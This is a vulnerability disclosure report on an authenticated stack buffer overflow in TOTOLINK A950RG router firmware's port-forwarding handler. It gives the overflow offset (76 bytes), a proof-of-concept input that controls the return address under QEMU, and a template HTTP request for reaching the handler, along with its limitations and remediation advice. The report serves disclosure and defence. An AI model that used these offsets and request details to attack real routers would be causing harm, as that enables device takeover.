# Report 02 — setPortForwardRules comment Stack-based Buffer Overflow (A950RG)

| Field | Details |
|---|---|
| Vendor | TOTOLINK |
| Product | A950RG |
| Firmware | V4.1.2cu.5268_B20221104 |
| SHA-256 | `fcf25f006f30575abb7356f0dd4325c4c952bd77f76b98166fbeb0de6c3d2c4f` |
| Binary | `/lib/cste_modules/firewall.so` |
| Function | `firewall.so:setPortForwardRules` |
| CWE | CWE-121 |
| Auth required | Yes — valid web session |
| CVSS 3.1 | 7.2 — AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H (HIGH) |
| Firmware download | https://www.totolink.tw/support_view/A950RG |

## Summary

`firewall.so:setPortForwardRules` copies the request field `comment` into a 32-byte stack buffer with an unbounded `strcpy`. 76 bytes of input reach the saved return address. With `76*A + BBBB`, the exact vendor handler returned to `0x42424242` under QEMU, while a short comment returned normally. An authenticated attacker can corrupt the stack of the management service and control the saved return address.

## Root Cause

### Vulnerability — unbounded `strcpy` of `comment`

```
POST /cgi-bin/cstecgi.cgi  {"topicurl":"setting/setPortForwardRules", ...}
  -> comment (attacker-controlled)
  -> firewall.so:setPortForwardRules (Ghidra 0x14b50)
  -> strcpy(<32-byte stack buffer>, comment)
  -> saved $ra overwritten (offset 76)
```

- No length check is applied to `comment` before the copy.
- No stack canary was identified; `firewall.so` has `canary=false`, `nx=false` and an executable stack.
- `setting/setPortForwardRules` is subject to the CGI session-token check, so a valid session is required.

## PoC

### Environment

- Vendor firmware rootfs executed under QEMU user-mode in a disposable, rootless sandbox.
- The vulnerable handler is invoked directly from the exact vendor module, with request and AP-MIB APIs backed by test fixtures.
- Loopback-only / private network namespace; no physical or internet-facing router was contacted.

### Step 1 — Benign control

```sh
python3 poc/repro_portforward_overflow_qemu.py
```

A short `comment` value: the handler returns normally.

### Step 2 — Saved return address overwrite

The same script then supplies `comment = 76*"A" + "BBBB"`. QEMU GDB reports:

```
r31 = 0x42424242
pc  = 0x42424242
```

### Request shape

The handler is reached through the authenticated management endpoint:

```http
POST /cgi-bin/cstecgi.cgi HTTP/1.1
Host: <router-ip>
Content-Type: application/json
Cookie: SESSION_ID=<valid-session>

{"topicurl":"setting/setPortForwardRules","token":"<valid-session>", <other port-forwarding fields as sent by the web UI>, "comment":"<76 bytes> + <return address>"}
```

### Oracle scripts

| File | Purpose |
|---|---|
| `poc/repro_portforward_overflow_qemu.py` | Exact-module harness: benign control and `$ra` overwrite |

## Impact

- Stack memory corruption in the management service, with control of the saved return address.
- Denial of service of the request handler.
- Because the stack is executable and no stack canary is present, arbitrary code execution in the context of the service is a plausible outcome.

**Preconditions:** valid web session; access to the management interface.

## Validation

| Item | Status |
|---|---|
| Environment | QEMU user-mode, isolated sandbox (exact vendor module) |
| Reproduction level | Handler-level (direct invocation of the vulnerable function) |
| Full HTTP path | Not demonstrated |
| Network isolation | Loopback-only / private namespace |
| Controls | Short comment returns normally |
| Data | Synthetic only |
| Physical device tested | No |
| Evidence artifacts | `poc/repro_portforward_overflow_qemu.py` |

## Limitations

- Reproduced at handler level; the request was not delivered end-to-end through lighttpd, the CGI dispatcher and session validation.
- Code execution was not demonstrated for this handler.
- The privilege level of the service process on a physical device was not verified.

## Remediation

1. Replace `strcpy`/`strcat`/`sprintf` with bounded variants (`snprintf`, `strlcpy`) sized to the destination.
2. Reject inputs longer than the documented field length on the server side before copying.
3. Build with stack protector, non-executable stack and ASLR.
4. Restrict the management interface to trusted networks.

## Credit

- Please credit: doanmanhducz (Dokja Doan)
